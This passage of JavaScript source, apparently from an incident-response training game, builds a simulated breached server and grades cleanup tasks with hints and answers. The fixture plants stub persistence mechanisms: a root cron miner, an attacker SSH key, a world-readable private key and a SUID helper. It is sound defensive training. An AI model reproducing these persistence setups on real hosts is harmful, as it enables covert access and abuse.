        ip: '203.0.113.90',
        decoy: '198.51.100.40',
        user: 'deploy',
        from: '203.0.113.90',
      })),
      d('/etc/cron.d', 0o755, 0, 0),
      f('/etc/cron.d/nightowl', 0o644, 0, 0, '* * * * * root /tmp/.cache/miner\n'),
      d('/tmp/.cache', 0o755, 0, 0),
      f('/tmp/.cache/miner', 0o755, 0, 0, '#!/bin/sh\n# xmrig wrapper\n'),
      d('/home/deploy', 0o755, 1001, 1001),
      d('/home/deploy/.ssh', 0o700, 1001, 1001),
      f('/home/deploy/.ssh/id_rsa', 0o666, 1001, 1001, '-----BEGIN OPENSSH PRIVATE KEY-----\ndeploy-key\n-----END OPENSSH PRIVATE KEY-----\n'),
      f('/home/deploy/.ssh/authorized_keys', 0o644, 1001, 1001, DEPLOY_KEY + '\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINightOwl attacker@night\n'),
      f('/usr/local/bin/.updater', 0o4755, 0, 0, '#!/bin/sh\necho pwned\n'),
    ], BASE_PROCS.concat([
      { pid: 2468, uid: 0, stat: 'R', cmd: '/tmp/.cache/miner --url pool.example' },
    ])),
    objectives: [
      {
        id: 'ip',
        text: 'Find the attacking IP in the auth log',
        hints: [
          'Failed password lines repeat the source address. One other address failed a single time.',
          'grep "Failed password" /var/log/auth.log',
        ],
        explain: '203.0.113.90 failed many times and then got an Accepted password for deploy. 198.51.100.40 was a single miss.',
        check: (s) => inv(s).some((i) => i.argv[0] === 'grep' && i.stdout.includes('203.0.113.90') && i.stdout.includes('Failed password')),
      },
      {
        id: 'kill',
        text: 'Stop the miner process',
        hints: ['ps shows the command line. The miner is pid 2468 and it is root.', 'sudo kill 2468'],
        explain: 'Pid 2468 is no longer running. The cron job would start it again, so stopping the process is only the first step.',
        check: (s) => !s.procs.some((p) => p.pid === 2468),
      },
      {
        id: 'cron',
        text: 'Delete the nightowl cron job and the miner script',
        hints: [
          'Read /etc/cron.d/nightowl to see the script path.',
          'sudo rm /etc/cron.d/nightowl and sudo rm /tmp/.cache/miner',
        ],
        explain: 'The schedule and the script are both gone, so a reboot or the next minute will not bring the miner back.',
        check: (s) => !peek(s, '/etc/cron.d/nightowl') && !peek(s, '/tmp/.cache/miner'),
      },
      {
        id: 'key',
        text: 'Set the deploy private key to mode 600',
        hints: ['The key is /home/deploy/.ssh/id_rsa and deploy owns it. chmod needs sudo.', 'sudo chmod 600 /home/deploy/.ssh/id_rsa'],
        explain: 'The key was mode 666, so every account could read it. 600 locks it to the owner.',
        check: (s) => modeOf(s, '/home/deploy/.ssh/id_rsa') === 0o600,
      },
      {
        id: 'suid',
        text: 'Remove the planted SUID file and keep /usr/bin/passwd',
        hints: ['find /usr -type f -perm -4000 shows passwd and one more file.', 'sudo rm /usr/local/bin/.updater'],
        explain: '.updater was a SUID root shell helper under /usr/local/bin. passwd stays, because users still need a way to change passwords.',
        check: (s) => !peek(s, '/usr/local/bin/.updater') && modeOf(s, '/usr/bin/passwd') === 0o4755,
      },
      {
        id: 'keys',
        text: 'Remove the deploy authorized_keys file',
        hints: ['The directory is locked to deploy, so sudo rm the file.', 'sudo rm /home/deploy/.ssh/authorized_keys'],
        explain: 'The attacker key can no longer log in. Deploy will put their own public key back. The briefing kept a copy of that key.',
        check: (s) => !peek(s, '/home/deploy/.ssh/authorized_keys'),
      },
      {
        id: 'report',
        text: 'Write /home/analyst/report.txt with the IP and the word contained',
        hints: [
          'echo can write your own file. The IP is the one from the failed logins.',
          'echo "203.0.113.90 contained" > /home/analyst/report.txt',
        ],
        explain: 'The report is the handoff. It names the source and states that the host was contained.',
        check: (s) => {
          const body = text(s, '/home/analyst/report.txt') || '';
          return body.includes('203.0.113.90') && /contained/i.test(body);
        },
      },
    ],
  },
];

export const SANDBOX = {
  id: 'sandbox',
  title: 'Free Play',
  tier: 'Sandbox',
  xp: 0,
  summary: 'A quiet machine with sample files. Nothing is graded.',
  briefing: 'Same shell, no objectives. Try the commands, break things, and reset when you want a clean disk. Sample files live in ~/samples. There is also a hidden note.',
  debrief: '',
  ...scenario([
    f('/home/analyst/README.txt', 0o644, 1000, 1000, 'Free play.\nCommands: pwd ls cd cat less head tail touch mkdir rm cp mv echo grep find chmod chown whoami id sudo ps kill history clear man help file wc sort uniq cut\nPipes and > >> work. sudo is simulated and needs no password.\n'),
    d('/home/analyst/samples', 0o755, 1000, 1000),
    f('/home/analyst/samples/roster.csv', 0o644, 1000, 1000, 'ada,blue\ngrace,blue\nada,red\nlinus,green\n'),
    f('/home/analyst/samples/auth.log', 0o644, 1000, 1000, 'Failed password for root from 192.0.2.10 port 22 ssh2\nFailed password for root from 192.0.2.10 port 23 ssh2\nAccepted password for analyst from 192.0.2.20 port 22 ssh2\n'),
    f('/home/analyst/.hidden-tip', 0o644, 1000, 1000, 'You found the sandbox note. ls -a is a habit worth keeping.\n'),
  ]),
  objectives: [],
};

export function grade(mission, session) {
  return (mission.objectives || []).map((o) => ({
    id: o.id,
    text: o.text,
    explain: o.explain,
    hints: o.hints,
    done: !!o.check(session),
  }));
}

export { HINT_COST };
